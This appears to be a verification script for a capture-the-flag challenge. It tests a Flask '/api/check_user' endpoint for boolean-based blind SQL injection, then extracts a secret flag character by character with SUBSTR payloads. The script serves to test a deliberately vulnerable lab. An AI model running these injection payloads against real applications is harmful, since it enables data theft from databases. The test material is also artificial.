import sys
import os

TEST_FLAG = "CTF{test_sqli_dynamic_998877}"
os.environ["FLAG"] = TEST_FLAG
sys.path.insert(0, os.path.dirname(__file__))

import init_db
import app

init_db.init_database()
client = app.app.test_client()

r_norm = client.post('/api/check_user', json={'username': 'admin'}).get_json()
assert r_norm['exists'] is True, f"Admin should exist, got {r_norm}"

r_none = client.post('/api/check_user', json={'username': 'nonexistent'}).get_json()
assert r_none['exists'] is False, f"Nonexistent should not exist, got {r_none}"

r_true = client.post('/api/check_user', json={'username': "nobody' OR 1=1 --"}).get_json()
assert r_true['exists'] is True, f"Boolean True failed, got {r_true}"

r_false = client.post('/api/check_user', json={'username': "nobody' OR 1=2 --"}).get_json()
assert r_false['exists'] is False, f"Boolean False failed, got {r_false}"

extracted = ""
for i in range(1, len(TEST_FLAG) + 1):
    for c in "CTF{}_abcdefghijklmnopqrstuvwxyz0123456789":
        payload = f"nobody' OR (SELECT SUBSTR(flag, {i}, 1) FROM secret_vault) = '{c}' --"
        res = client.post('/api/check_user', json={'username': payload}).get_json()
        if res.get('exists'):
            extracted += c
            break

assert extracted == TEST_FLAG, f"Expected '{TEST_FLAG}', got '{extracted}'"
print("SUCCESS: SQLi Blind unit test verified perfectly! Dynamic flag extracted:", extracted)
